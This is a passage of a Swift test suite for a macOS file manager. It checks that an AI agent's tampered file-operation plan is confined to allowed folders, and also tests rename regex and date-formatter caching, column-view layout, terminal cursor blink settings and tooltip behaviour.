    func aiPlanExecutorEnforcesMCPRootContainmentAndSameDirRename() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let root = dir.appendingPathComponent("AllowedRoot", isDirectory: true)
        let sub = root.appendingPathComponent("Sub", isDirectory: true)
        let outside = dir.appendingPathComponent("Outside", isDirectory: true)
        try FileManager.default.createDirectory(at: sub, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: outside, withIntermediateDirectories: true)

        let srcInRoot = root.appendingPathComponent("doc.txt")
        let srcOutside = outside.appendingPathComponent("secret_marker.txt")
        try Data("hello".utf8).write(to: srcInRoot)
        try Data("outside".utf8).write(to: srcOutside)

        let db = try SQLiteDatabase(url: dir.appendingPathComponent("mcp-exec.sqlite"))
        let journal = TransactionJournal(database: db)

        var scopedSettings = AISettings()
        scopedSettings.indexedRoots = [root.path]

        let tamperedMCPPlan = AIActionPlan(
            origin: .mcpAgent(clientName: "TamperedPendingPlan"),
            title: "Tampered MCP plan",
            summary: "Should drop out-of-root and cross-directory rename operations",
            operations: [
                AIFileOperation(
                    kind: .move, sourceURL: srcInRoot, destinationURL: outside.appendingPathComponent("escaped.txt"), rationale: "escape root", isApproved: true
                ),
                AIFileOperation(
                    kind: .move, sourceURL: srcOutside, destinationURL: root.appendingPathComponent("imported.txt"), rationale: "outside source",
                    isApproved: true),
                AIFileOperation(
                    kind: .rename, sourceURL: srcInRoot, destinationURL: sub.appendingPathComponent("doc_moved.txt"), rationale: "cross-dir rename",
                    isApproved: true),
                AIFileOperation(
                    kind: .rename, sourceURL: srcInRoot, destinationURL: root.appendingPathComponent("doc_renamed.txt"), rationale: "valid same-dir rename",
                    isApproved: true),
            ]
        )

        let report = AIPlanExecutor.execute(plan: tamperedMCPPlan, journal: journal, settings: scopedSettings)
        #expect(report.errors.isEmpty)
        #expect(report.succeededCount == 1)
        #expect(FileManager.default.fileExists(atPath: root.appendingPathComponent("doc_renamed.txt").path))
        #expect(!FileManager.default.fileExists(atPath: outside.appendingPathComponent("escaped.txt").path))
        #expect(!FileManager.default.fileExists(atPath: sub.appendingPathComponent("doc_moved.txt").path))
        #expect(FileManager.default.fileExists(atPath: srcOutside.path))

        // Empty indexedRoots must fail closed for MCP plans
        var emptySettings = AISettings()
        emptySettings.indexedRoots = []
        let failClosedPlan = AIActionPlan(
            origin: .mcpAgent(clientName: "TamperedPendingPlan"),
            title: "Empty roots MCP plan",
            summary: "Should fail closed",
            operations: [
                AIFileOperation(
                    kind: .rename, sourceURL: root.appendingPathComponent("doc_renamed.txt"), destinationURL: root.appendingPathComponent("doc_v2.txt"),
                    rationale: "blocked when empty", isApproved: true)
            ]
        )
        let closedReport = AIPlanExecutor.execute(plan: failClosedPlan, journal: journal, settings: emptySettings)
        #expect(closedReport.succeededCount == 0)
        #expect(FileManager.default.fileExists(atPath: root.appendingPathComponent("doc_renamed.txt").path))
        #expect(!FileManager.default.fileExists(atPath: root.appendingPathComponent("doc_v2.txt").path))
    }

    @Test("BatchRenameRule caches regexes and aiSemantic formatters with invalid pattern handling and eviction")
    func batchRenameCachedRegexAndFormatterEquivalence() throws {
        let pattern = #"^IMG_(\d+)_([A-Za-z]+)$"#
        let re1 = RenamePresetStore.cachedRegex(pattern: pattern)
        let re2 = RenamePresetStore.cachedRegex(pattern: pattern)
        #expect(re1 != nil)
        #expect(re1 === re2)

        var replaceRule = BatchRenameRule()
        replaceRule.mode = .addReplace
        replaceRule.useRegex = true
        replaceRule.findText = pattern
        replaceRule.replaceText = "$2_$1"
        #expect(replaceRule.apply(to: "IMG_042_Trip.jpg", index: 0) == "Trip_042.jpg")

        var removeRule = BatchRenameRule()
        removeRule.mode = .remove
        removeRule.useRegex = true
        removeRule.findText = #"_draft\d+"#
        #expect(removeRule.apply(to: "report_draft12.pdf", index: 0) == "report.pdf")

        // Invalid regex returns nil and leaves filenames unchanged without throwing
        let invalidPattern = "[unclosed("
        #expect(RenamePresetStore.cachedRegex(pattern: invalidPattern) == nil)
        #expect(RenamePresetStore.cachedRegex(pattern: invalidPattern) == nil)

        replaceRule.findText = invalidPattern
        #expect(replaceRule.apply(to: "IMG_042_Trip.jpg", index: 0) == "IMG_042_Trip.jpg")
        removeRule.findText = invalidPattern
        #expect(removeRule.apply(to: "report_draft12.pdf", index: 0) == "report_draft12.pdf")

        // Eviction past 32-entry cap continues to compile and match accurately
        for i in 0..<40 {
            let p = "item_\(i)_(\\d+)"
            let compiled = RenamePresetStore.cachedRegex(pattern: p)
            #expect(compiled != nil)
        }
        replaceRule.findText = #"^IMG_(\d+)$"#
        replaceRule.replaceText = "Shot_$1"
        #expect(replaceRule.apply(to: "IMG_99.png", index: 0) == "Shot_99.png")

        // .aiSemantic output matches fresh DateFormatter("yyyy-MM-dd")
        let refDate = Date(timeIntervalSince1970: 1_780_000_000)
        let freshFmt = DateFormatter()
        freshFmt.dateFormat = "yyyy-MM-dd"
        let expectedDateStr = freshFmt.string(from: refDate)

        var aiRule = BatchRenameRule()
        aiRule.mode = .aiSemantic
        aiRule.aiPattern = "{date}_{YYYY}_{kind}_{topic}_{index}"
        let aiOut = aiRule.apply(to: "IMG_invoice_q4.pdf", index: 2, referenceDate: refDate)
        #expect(aiOut == "\(expectedDateStr)_\(String(expectedDateStr.prefix(4)))_发票_invoice_q4_03.pdf")
    }

    @Test("FileService.expandTemplateVariables caches POSIX date formatters and handles eviction")
    func fileServiceTemplateDateFormatterCacheAndEviction() throws {
        var comps = DateComponents()
        comps.year = 2026
        comps.month = 12
        comps.day = 5
        comps.hour = 9
        comps.minute = 30
        comps.second = 45
        let fixedDate = try #require(Calendar(identifier: .gregorian).date(from: comps))

        let posixDay = DateFormatter()
        posixDay.locale = Locale(identifier: "en_US_POSIX")
        posixDay.dateFormat = "yyyy-MM-dd"

        let posixTime = DateFormatter()
        posixTime.locale = Locale(identifier: "en_US_POSIX")
        posixTime.dateFormat = "HHmmss"

        let expanded = FileService.expandTemplateVariables(
            "log_$date(yyyy-MM-dd)_$date(HHmmss)_$date(   )_$year.txt",
            now: fixedDate
        )
        let expectedDay = posixDay.string(from: fixedDate)
        let expectedTime = posixTime.string(from: fixedDate)
        #expect(expanded == "log_\(expectedDay)_\(expectedTime)_\(expectedDay)_2026.txt")

        // Eviction past 32-entry cap preserves POSIX formatting accuracy
        for i in 0..<40 {
            let formatted = FileService.formatTemplateDate(fixedDate, format: "yyyyMMdd'-\(i)'")
            #expect(formatted == "20261205-\(i)")
        }
        #expect(FileService.formatTemplateDate(fixedDate, format: "yyyy-MM-dd") == expectedDay)
    }

    @Test("Cached regex and date formatters handle concurrent access and fast batch runtime")
    func cachedFormattersAndRegexesConcurrencyAndBatchRuntime() async throws {
        var comps = DateComponents()
        comps.year = 2026
        comps.month = 12
        comps.day = 13
        comps.hour = 14
        comps.minute = 15
        let fixedDate = try #require(Calendar(identifier: .gregorian).date(from: comps))

        var regexRule = BatchRenameRule()
        regexRule.mode = .addReplace
        regexRule.useRegex = true
        regexRule.findText = #"^IMG_(\d+)$"#
        regexRule.replaceText = "Photo_$1"

        var invalidRule = BatchRenameRule()
        invalidRule.mode = .remove
        invalidRule.useRegex = true
        invalidRule.findText = "([broken"

        var aiRule = BatchRenameRule()
        aiRule.mode = .aiSemantic
        aiRule.aiPattern = "{date}_{kind}_{topic}"

        let freshDefault = DateFormatter()
        freshDefault.dateFormat = "yyyy-MM-dd"
        let expectedAIStr = "\(freshDefault.string(from: fixedDate))_文档_report.pdf"

        let freshPosix = DateFormatter()
        freshPosix.locale = Locale(identifier: "en_US_POSIX")
        freshPosix.dateFormat = "yyyy-MM-dd"
        let expectedTplStr = "note_\(freshPosix.string(from: fixedDate))_2026.md"

        let capturedRegexRule = regexRule
        let capturedInvalidRule = invalidRule
        let capturedAIRule = aiRule

        let allMatched = await withTaskGroup(of: Bool.self) { group in
            for worker in 0..<8 {
                group.addTask {
                    for i in 0..<100 {
                        let idx = worker * 100 + i
                        if capturedRegexRule.apply(to: "IMG_\(idx).jpg", index: idx) != "Photo_\(idx).jpg" {
                            return false
                        }
                        if capturedInvalidRule.apply(to: "keep_\(idx).txt", index: idx) != "keep_\(idx).txt" {
                            return false
                        }
                        if capturedAIRule.apply(to: "IMG_report.pdf", index: idx, referenceDate: fixedDate) != expectedAIStr {
                            return false
                        }
                        if FileService.expandTemplateVariables("note_$date(yyyy-MM-dd)_$year.md", now: fixedDate) != expectedTplStr {
                            return false
                        }
                    }
                    return true
                }
            }
            var ok = true
            for await result in group {
                ok = ok && result
            }
            return ok
        }
        #expect(allMatched)

        // Before-and-after batch runtime comparison across 1,000 items
        let sampleNames = (0..<1_000).map { "IMG_\($0).jpg" }
        let clock = ContinuousClock()
        var uncachedResults: [String] = []
        uncachedResults.reserveCapacity(sampleNames.count)
        let uncachedElapsed = clock.measure {
            for name in sampleNames {
                let ns = name as NSString
                let stem = ns.deletingPathExtension
                let ext = ns.pathExtension
                if let re = try? NSRegularExpression(pattern: #"^IMG_(\d+)$"#) {
                    let range = NSRange(stem.startIndex..<stem.endIndex, in: stem)
                    let replaced = re.stringByReplacingMatches(in: stem, range: range, withTemplate: "Photo_$1")
                    let df = DateFormatter()
                    df.locale = Locale(identifier: "en_US_POSIX")
                    df.dateFormat = "yyyy-MM-dd"
                    uncachedResults.append("\(replaced)_\(df.string(from: fixedDate)).\(ext)")
                }
            }
        }

        var cachedResults: [String] = []
        cachedResults.reserveCapacity(sampleNames.count)
        let cachedElapsed = clock.measure {
            for (idx, name) in sampleNames.enumerated() {
                let renamed = regexRule.apply(to: name, index: idx, referenceDate: fixedDate)
                let ns = renamed as NSString
                let stamped = FileService.expandTemplateVariables("\(ns.deletingPathExtension)_$date(yyyy-MM-dd).\(ns.pathExtension)", now: fixedDate)
                cachedResults.append(stamped)
            }
        }

        #expect(cachedResults == uncachedResults)
        #expect(uncachedElapsed > .zero)
        #expect(cachedElapsed < .seconds(2), "1,000 cached rename + template evaluations took \(cachedElapsed) vs uncached \(uncachedElapsed)")
    }

    private final class ColumnsMockDraggingInfo: NSObject, NSDraggingInfo {
        private let ownedPasteboard: NSPasteboard
        private let operationMask: NSDragOperation
        private let location: NSPoint

        init(urls: [URL], mask: NSDragOperation = [.copy, .move, .link], location: NSPoint = .zero) {
            let pb = NSPasteboard.withUniqueName()
            pb.writeObjects(urls as [NSURL])
            self.ownedPasteboard = pb
            self.operationMask = mask
            self.location = location
            super.init()
        }

        deinit {
            ownedPasteboard.releaseGlobally()
        }

        var draggingPasteboard: NSPasteboard { ownedPasteboard }
        var draggingSourceOperationMask: NSDragOperation { operationMask }
        var draggingLocation: NSPoint { location }
        var draggingDestinationWindow: NSWindow? { nil }
        var draggedImageLocation: NSPoint { .zero }
        var draggedImage: NSImage? { nil }
        var draggingSource: Any? { nil }
        var draggingSequenceNumber: Int { 0 }
        var draggingFormation: NSDraggingFormation {
            get { .default }
            set {}
        }
        var animatesToDestination: Bool {
            get { false }
            set {}
        }
        var numberOfValidItemsForDrop: Int {
            get { 1 }
            set {}
        }
        var springLoadingHighlight: NSSpringLoadingHighlight { .none }

        func slideDraggedImage(to screenPoint: NSPoint) {}
        override func namesOfPromisedFilesDropped(atDestination dropDestination: URL) -> [String]? { nil }
        func enumerateDraggingItems(
            options enumOpts: NSDraggingItemEnumerationOptions,
            for view: NSView?,
            classes classArray: [AnyClass],
            searchOptions: [NSPasteboard.ReadingOptionKey: Any],
            using block: (NSDraggingItem, Int, UnsafeMutablePointer<ObjCBool>) -> Void
        ) {}
        func resetSpringLoading() {}
    }

    @MainActor
    @Test("FileColumnsView caches idealWidth across layout passes and invalidates on reload, showFileExtensions toggle, and applyTheme")
    func columnsViewIdealWidthCacheAndInvalidation() async throws {
        _ = NSApplication.shared
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let state = AppState.shared
        let saved = state.settings
        defer { state.updateSettings { $0 = saved } }
        state.updateSettings { $0.showFileExtensions = true }

        let fileWithLongExt = "column_width_cache_regression_document_name.superlongcustomextension"
        try Data("x".utf8).write(to: dir.appendingPathComponent(fileWithLongExt))

        let colView = FileColumnsView(frame: NSRect(x: 0, y: 0, width: 640, height: 320))
        colView.currentDirectory = dir
        let entries = FileService.loadEntries(at: dir)
        colView.setEntries(entries)
        colView.layoutSubtreeIfNeeded()

        let initialWidth = colView.columnWidths[0]
        let initialComputes = colView.idealWidthComputationCountsForTesting[0]
        #expect(initialWidth > 230)
        #expect(initialComputes >= 1)

        // Repeated resize layout passes must hit the idealWidth cache (0 recomputations)
        for nextW in [680, 760, 840, 920] {
            colView.frame = NSRect(x: 0, y: 0, width: CGFloat(nextW), height: 320)
            colView.layoutSubtreeIfNeeded()
        }
        #expect(colView.idealWidthComputationCountsForTesting[0] == initialComputes)
        #expect(colView.columnWidths[0] == initialWidth)

        // Toggling showFileExtensions without replacing entries invalidates cache on next idealWidth read
        state.updateSettings { $0.showFileExtensions = false }
        colView.needsLayout = true
        colView.layoutSubtreeIfNeeded()
        #expect(colView.idealWidthComputationCountsForTesting[0] == initialComputes + 1)
        #expect(colView.columnWidths[0] < initialWidth)

        // applyTheme() invalidates cached width and recomputes via layoutColumns()
        colView.applyTheme()
        #expect(colView.idealWidthComputationCountsForTesting[0] == initialComputes + 2)

        // Entry reload invalidates cached width and reflects new longest filename
        let longerFile = "column_width_cache_regression_document_name_extended_with_much_longer_title_for_reload_check.txt"
        try Data("y".utf8).write(to: dir.appendingPathComponent(longerFile))
        colView.reloadColumn(at: 0, directory: dir, selecting: nil)
        await colView.waitForPendingColumnLoads()
        colView.layoutSubtreeIfNeeded()
        #expect(colView.idealWidthComputationCountsForTesting[0] == initialComputes + 3)
        #expect(colView.columnWidths[0] > initialWidth)

        // Typography tier change also invalidates cached width
        colView.setTypographyTier(.compact)
        colView.layoutSubtreeIfNeeded()
        #expect(colView.idealWidthComputationCountsForTesting[0] == initialComputes + 4)
    }

    @MainActor
    @Test("FileColumnsView preserves ancestor selection and drag-hover highlights without duplicate refreshes")
    func columnsViewAncestorAndDragHighlightPreservation() async throws {
        _ = NSApplication.shared
        let dir = try makeTempDir()
        let externalDir = try makeTempDir()
        defer {
            try? FileManager.default.removeItem(at: dir)
            try? FileManager.default.removeItem(at: externalDir)
        }

        let folderA = dir.appendingPathComponent("FolderA", isDirectory: true)
        let subFolder = folderA.appendingPathComponent("SubFolder", isDirectory: true)
        let siblingInCol1 = folderA.appendingPathComponent("note.txt")
        let leafInCol2 = subFolder.appendingPathComponent("leaf.txt")
        let draggedFile = externalDir.appendingPathComponent("dragged.txt")

        try FileManager.default.createDirectory(at: subFolder, withIntermediateDirectories: true)
        try Data("n".utf8).write(to: siblingInCol1)
        try Data("l".utf8).write(to: leafInCol2)
        try Data("d".utf8).write(to: draggedFile)

        let colView = FileColumnsView(frame: NSRect(x: 0, y: 0, width: 760, height: 320))
        colView.currentDirectory = dir
        let rootEntries = FileService.loadEntries(at: dir)
        colView.setEntries(rootEntries, folderPlacement: .top)
        colView.layoutSubtreeIfNeeded()

        colView.selectURLs([folderA])
        await colView.waitForPendingColumnLoads()
        colView.layoutSubtreeIfNeeded()
        #expect(colView.columnSelectionCounts == [1, 0])
        #expect(colView.columnActiveFlagsForTesting == [true, false])

        // Select SubFolder in column 1: col 0 becomes inactive ancestor, col 1 becomes active
        colView.selectURLsForTesting([subFolder], inColumn: 1)
        await colView.waitForPendingColumnLoads()
        colView.layoutSubtreeIfNeeded()
        #expect(colView.columnSelectionCounts == [1, 1, 0])
        #expect(colView.columnActiveFlagsForTesting == [false, true, false])

        let theme = AppState.shared.resolvedTheme
        if let col0Snap = colView.columnCellHighlightSnapshotForTesting(column: 0, row: 0) {
            #expect(col0Snap.backgroundColor == theme.rowSelectedUnfocused)
            #expect(col0Snap.borderWidth == 0)
        }
        if let col1Snap = colView.columnCellHighlightSnapshotForTesting(column: 1, row: 0) {
            #expect(col1Snap.backgroundColor == theme.rowSelected)
            #expect(col1Snap.borderWidth == 0)
        }

        // Changing selection within column 1 must NOT trigger redundant refreshes on inactive ancestor column 0
        let col0RefreshesBefore = colView.highlightRefreshCountsForTesting[0]
        colView.selectURLsForTesting([siblingInCol1], inColumn: 1)
        await colView.waitForPendingColumnLoads()
        colView.layoutSubtreeIfNeeded()
        #expect(colView.highlightRefreshCountsForTesting[0] == col0RefreshesBefore)
        #expect(colView.columnSelectionCounts == [1, 1])

        // Drag-hover validation highlights row/column and suppresses duplicate refreshes when target is unchanged
        let dragInfo = ColumnsMockDraggingInfo(urls: [draggedFile])
        let col0BeforeRowDrop = colView.highlightRefreshCountsForTesting[0]
        let rowDropOp = colView.validateColumnDropForTesting(column: 0, info: dragInfo, row: 0, operation: .on)
        #expect(!rowDropOp.isEmpty)
        let col0AfterFirstRowDrop = colView.highlightRefreshCountsForTesting[0]
        #expect(col0AfterFirstRowDrop == col0BeforeRowDrop + 1)
        #expect(colView.columnDropBorderWidthForTesting(column: 0) == 0)
        if let dropSnap = colView.columnCellHighlightSnapshotForTesting(column: 0, row: 0) {
            #expect(dropSnap.borderWidth == 1.5)
        }

        // Repeating identical validateDrop must not re-run refreshRowHighlights()
        let repeatRowDropOp = colView.validateColumnDropForTesting(column: 0, info: dragInfo, row: 0, operation: .on)
        #expect(repeatRowDropOp == rowDropOp)
        #expect(colView.highlightRefreshCountsForTesting[0] == col0AfterFirstRowDrop)

        // Switching to column-level drop target updates column border once and deduplicates repeats
        let colDropOp = colView.validateColumnDropForTesting(column: 0, info: dragInfo, row: -1, operation: .above)
        #expect(!colDropOp.isEmpty)
        let col0AfterColDrop = colView.highlightRefreshCountsForTesting[0]
        #expect(col0AfterColDrop == col0AfterFirstRowDrop + 1)
        #expect(colView.columnDropBorderWidthForTesting(column: 0) == 2)

        _ = colView.validateColumnDropForTesting(column: 0, info: dragInfo, row: -1, operation: .above)
        #expect(colView.highlightRefreshCountsForTesting[0] == col0AfterColDrop)

        colView.clearColumnDropHighlightsForTesting(column: 0)
        #expect(colView.columnDropBorderWidthForTesting(column: 0) == 0)
    }

    @MainActor
    @Test("FileColumnsView resize layout and selection highlight benchmark on 3-column 2,000-entry fixture")
    func columnsViewResizeAndSelectionBenchmark() async throws {
        _ = NSApplication.shared
        let root = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: root) }

        let level1 = root.appendingPathComponent("00_Level1", isDirectory: true)
        let level2 = level1.appendingPathComponent("00_Level2", isDirectory: true)
        try FileManager.default.createDirectory(at: level2, withIntermediateDirectories: true)

        // Build 2,000 entries across 3 columns (700 + 700 + 600)
        let fm = FileManager.default
        for i in 0..<699 {
            let name = String(format: "root_file_%04d.txt", i)
            fm.createFile(atPath: root.appendingPathComponent(name).path, contents: nil)
        }
        for i in 0..<699 {
            let name = String(format: "lvl1_file_%04d.txt", i)
            fm.createFile(atPath: level1.appendingPathComponent(name).path, contents: nil)
        }
        var leafURLs: [URL] = []
        leafURLs.reserveCapacity(600)
        for i in 0..<600 {
            let url = level2.appendingPathComponent(String(format: "lvl2_file_%04d.txt", i))
            fm.createFile(atPath: url.path, contents: nil)
            leafURLs.append(url)
        }

        let colView = FileColumnsView(frame: NSRect(x: 0, y: 0, width: 960, height: 360))
        colView.currentDirectory = root
        let rootEntries = FileService.loadEntries(at: root)
        colView.setEntries(rootEntries)
        colView.selectURLs([level1])
        await colView.waitForPendingColumnLoads()
        colView.selectURLsForTesting([level2], inColumn: 1)
        await colView.waitForPendingColumnLoads()
        colView.layoutSubtreeIfNeeded()
        #expect(colView.columnWidths.count == 3)

        // Benchmark resize layoutSubtreeIfNeeded() passes: O(C) cached width reads
        let computesBeforeResize = colView.idealWidthComputationCountsForTesting
        let clock = ContinuousClock()
        let resizeElapsed = clock.measure {
            for step in 0..<20 {
                colView.frame = NSRect(x: 0, y: 0, width: 900 + CGFloat((step % 5) * 24), height: 360)
                colView.layoutSubtreeIfNeeded()
            }
        }
        #expect(colView.idealWidthComputationCountsForTesting == computesBeforeResize)
        #expect(resizeElapsed < .seconds(1.0), "20 resize passes on 3-column 2,000-entry fixture took \(resizeElapsed)")

        // Benchmark selection highlight updates: O(V) visible + changed rows, 0 ancestor column sweeps
        let col0RefreshesBefore = colView.highlightRefreshCountsForTesting[0]
        let col1RefreshesBefore = colView.highlightRefreshCountsForTesting[1]
        colView.selectURLsForTesting([leafURLs[0]], inColumn: 2)
        let col0AfterActivation = colView.highlightRefreshCountsForTesting[0]
        let col1AfterActivation = colView.highlightRefreshCountsForTesting[1]
        #expect(col0AfterActivation == col0RefreshesBefore)
        #expect(col1AfterActivation == col1RefreshesBefore + 1)

        let selectElapsed = clock.measure {
            for step in 0..<20 {
                let target = leafURLs[step % 2 == 0 ? 1 : 2]
                colView.selectURLsForTesting([target], inColumn: 2)
            }
        }
        #expect(colView.highlightRefreshCountsForTesting[0] == col0AfterActivation)
        #expect(colView.highlightRefreshCountsForTesting[1] == col1AfterActivation)
        #expect((colView.lastRefreshedRowCountsForTesting[safe: 2] ?? 600) < 100)
        #expect(selectElapsed < .seconds(1.0), "20 selection updates on 3-column 2,000-entry fixture took \(selectElapsed)")

        // Also exercise selectURLs(_:) on root column
        let rootSelectElapsed = clock.measure {
            colView.selectURLs([level1])
        }
        await colView.waitForPendingColumnLoads()
        #expect((colView.lastRefreshedRowCountsForTesting.first ?? 700) < 100)
        #expect(rootSelectElapsed < .seconds(1.0), "Root selectURLs took \(rootSelectElapsed)")
    }

    @Test("UserSettings embeddedTerminalCursorBlink defaults to true and persists across Codable and SettingsStore")
    func userSettingsEmbeddedTerminalCursorBlinkPersistence() throws {
        let legacyJSON = #"{"themePreset":"北境蓝灰"}"#
        let legacy = try JSONDecoder().decode(UserSettings.self, from: Data(legacyJSON.utf8))
        #expect(legacy.embeddedTerminalCursorBlink == true)

        var custom = UserSettings()
        #expect(custom.embeddedTerminalCursorBlink == true)
        custom.embeddedTerminalCursorBlink = false

        let encoded = try JSONEncoder().encode(custom)
        let decoded = try JSONDecoder().decode(UserSettings.self, from: encoded)
        #expect(decoded.embeddedTerminalCursorBlink == false)

        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        let fileURL = dir.appendingPathComponent("settings.json")
        #expect(SettingsStore.save(custom, to: fileURL) == true)
        let loaded = SettingsStore.load(from: fileURL)
        #expect(loaded.embeddedTerminalCursorBlink == false)
    }

    @MainActor
    @Test("TerminalCanvasView gates cursor blinking on Reduce Motion, MotionSpeed.off, and cursor blink preference")
    func terminalCanvasViewGatesCursorBlinkOnMotionAndPreference() {
        let originalMotion = AppState.shared.settings.motionSpeed
        let originalCursorBlink = AppState.shared.settings.embeddedTerminalCursorBlink
        let originalLaunchMode = AppState.shared.settings.terminalLaunchMode

        let panel = EmbeddedTerminalPanelView(frame: NSRect(x: 0, y: 0, width: 420, height: 300))
        let win = NSWindow(contentRect: panel.bounds, styleMask: [.borderless], backing: .buffered, defer: false)
        win.contentView = panel

        defer {
            win.makeFirstResponder(nil)
            AppState.shared.updateSettings {
                $0.motionSpeed = originalMotion
                $0.embeddedTerminalCursorBlink = originalCursorBlink
                $0.terminalLaunchMode = originalLaunchMode
            }
            AppState.shared.notifyTerminalSettingsChanged()
        }

        AppState.shared.updateSettings {
            $0.motionSpeed = .snappy
            $0.embeddedTerminalCursorBlink = true
            $0.terminalLaunchMode = .embedded
        }

        var reduceMotion = false
        panel.canvasView.reduceMotionProvider = { reduceMotion }

        // Default focused state with blinking enabled starts the blink timer.
        #expect(win.makeFirstResponder(panel.canvasView) == true)
        #expect(panel.canvasView.shouldBlinkCursor == true)
        #expect(panel.canvasView.isCursorBlinkTimerActiveForTesting == true)
        #expect(panel.canvasView.isCursorBlinkVisibleForTesting == true)

        // Disabling embeddedTerminalCursorBlink stops the timer and keeps the cursor steady and visible.
        AppState.shared.updateSettings { $0.embeddedTerminalCursorBlink = false }
        panel.syncCursorBlinkState()
        #expect(panel.canvasView.shouldBlinkCursor == false)
        #expect(panel.canvasView.isCursorBlinkTimerActiveForTesting == false)
        #expect(panel.canvasView.isCursorBlinkVisibleForTesting == true)

        // Re-focusing while disabled does not schedule a timer.
        win.makeFirstResponder(nil)
        #expect(win.makeFirstResponder(panel.canvasView) == true)
        #expect(panel.canvasView.isCursorBlinkTimerActiveForTesting == false)
        #expect(panel.canvasView.isCursorBlinkVisibleForTesting == true)

        // Re-enabling resumes blinking live while focused.
        AppState.shared.updateSettings { $0.embeddedTerminalCursorBlink = true }
        panel.syncCursorBlinkState()
        #expect(panel.canvasView.shouldBlinkCursor == true)
        #expect(panel.canvasView.isCursorBlinkTimerActiveForTesting == true)

        // MotionSpeed.off emits .terminalSettings and stops blinking immediately.
        var terminalSettingsEvents = 0
        let obsID = AppState.shared.observe(.terminalSettings) {
            terminalSettingsEvents += 1
            panel.syncCursorBlinkState()
        }
        defer { AppState.shared.removeObserver(obsID) }

        AppState.shared.applyMotionSpeed(.off)
        #expect(terminalSettingsEvents == 1)
        #expect(panel.canvasView.shouldBlinkCursor == false)
        #expect(panel.canvasView.isCursorBlinkTimerActiveForTesting == false)
        #expect(panel.canvasView.isCursorBlinkVisibleForTesting == true)

        AppState.shared.applyMotionSpeed(.snappy)
        #expect(terminalSettingsEvents == 2)
        #expect(panel.canvasView.shouldBlinkCursor == true)
        #expect(panel.canvasView.isCursorBlinkTimerActiveForTesting == true)

        // Live macOS Reduce Motion toggle flows through applyTheme() and stops/restarts blinking.
        reduceMotion = true
        panel.applyTheme()
        #expect(panel.canvasView.shouldBlinkCursor == false)
        #expect(panel.canvasView.isCursorBlinkTimerActiveForTesting == false)
        #expect(panel.canvasView.isCursorBlinkVisibleForTesting == true)

        reduceMotion = false
        panel.applyTheme()
        #expect(panel.canvasView.shouldBlinkCursor == true)
        #expect(panel.canvasView.isCursorBlinkTimerActiveForTesting == true)

        // Preferences renders the cursor blink toggle in embedded mode and cross-page search finds it.
        let cursorBlinkTitle = GotooL10n.text("prefs.terminal.cursorBlinkTitle", defaultValue: "Built-in Terminal Cursor Blink")
        let prefs = PreferencesWindowController(restoreLastCategory: false)
        prefs.applySettingsSearchForTesting("blink")
        #expect(prefs.searchResultPageIDsForTesting.contains(.terminal))
        prefs.showPage(.terminal)
        #expect(prefs.renderedTextsInBodyForTesting.contains(cursorBlinkTitle))
    }

    @MainActor
    @Test("GotooTooltipController supports bubble hover retention across grace period and consumes Escape only when visible")
    func tooltipHoverRetentionAndEscapeConsumption() async throws {
        _ = NSApplication.shared

        let win = NSWindow(
            contentRect: NSRect(x: 120, y: 200, width: 420, height: 140),
            styleMask: [.borderless],
            backing: .buffered,
            defer: false
        )
        win.isReleasedWhenClosed = false
        defer {
            GotooTooltipController.shared.hide(immediately: true)
            win.close()
        }

        let content = NSView(frame: NSRect(x: 0, y: 0, width: 420, height: 140))
        win.contentView = content
        let iconBtn = IconToolButton(symbol: "chevron.left", tooltip: "后退 (⌘[)")
        iconBtn.frame = NSRect(x: 20, y: 40, width: 26, height: 26)
        content.addSubview(iconBtn)

        let ctrl = GotooTooltipController.shared
        #expect(ctrl.panelIgnoresMouseEvents == false)
        #expect(ctrl.panelIsNonActivating == true)
        #expect(GotooTooltipController.hoverHideGracePeriod >= 0.15)
        #expect(GotooTooltipController.hoverHideGracePeriod <= 0.20)

        // 1. Moving off anchor starts deferred hide; entering bubble cancels it
        ctrl.showImmediately(text: iconBtn.toolTip ?? "", for: iconBtn, anchorRect: iconBtn.bounds, trigger: .hover)
        #expect(ctrl.isVisible == true)
        #expect(ctrl.currentTrigger == .hover)

        ctrl.scheduleHoverHide(for: iconBtn, delay: 0.06)
        #expect(ctrl.isVisible == true)

        ctrl.handleBubbleHoverChanged(true)
        #expect(ctrl.isPointerInsideBubble == true)
        try await Task.sleep(for: .milliseconds(100))
        #expect(ctrl.isVisible == true)

        // 2. Exiting bubble after exiting anchor hides after grace period
        ctrl.handleBubbleHoverChanged(false)
        #expect(ctrl.isPointerInsideBubble == false)
        try await Task.sleep(for: .milliseconds(250))
        #expect(ctrl.isVisible == false)

        // 3. Plain Escape consumes event only when tooltip is visible
        let plainEsc = try #require(
            NSEvent.keyEvent(
                with: .keyDown,
                location: .zero,
                modifierFlags: [],
                timestamp: 0,
                windowNumber: win.windowNumber,
                context: nil,
                characters: "\u{1B}",
                charactersIgnoringModifiers: "\u{1B}",
                isARepeat: false,
                keyCode: 53
            ))
        #expect(ctrl.handleMonitoredEvent(plainEsc) != nil)

        ctrl.showImmediately(text: iconBtn.toolTip ?? "", for: iconBtn, anchorRect: iconBtn.bounds, trigger: .hover)
        #expect(ctrl.isVisible == true)
        #expect(ctrl.handleMonitoredEvent(plainEsc) == nil)
        #expect(ctrl.isVisible == false)

        // Subsequent Escape passes through untouched
        #expect(ctrl.handleMonitoredEvent(plainEsc) != nil)

        // Modifier + Escape is not consumed as plain Escape
        let cmdEsc = try #require(
            NSEvent.keyEvent(
                with: .keyDown,
                location: .zero,
                modifierFlags: [.command],
                timestamp: 0,
                windowNumber: win.windowNumber,
                context: nil,
                characters: "\u{1B}",
                charactersIgnoringModifiers: "\u{1B}",
                isARepeat: false,
                keyCode: 53
            ))
        ctrl.showImmediately(text: iconBtn.toolTip ?? "", for: iconBtn, anchorRect: iconBtn.bounds, trigger: .hover)
        #expect(ctrl.handleMonitoredEvent(cmdEsc) != nil)
        #expect(ctrl.isVisible == false)
    }

    @MainActor
    @Test("GotooTooltipController displays focus-triggered tooltips across custom controls and updates on arrow navigation")
    func tooltipFocusTriggersAcrossControlsAndArrowUpdates() throws {
        _ = NSApplication.shared

        let win = NSWindow(
            contentRect: NSRect(x: 100, y: 200, width: 640, height: 220),
            styleMask: [.titled],
            backing: .buffered,
            defer: false
        )
        win.isReleasedWhenClosed = false
        defer {
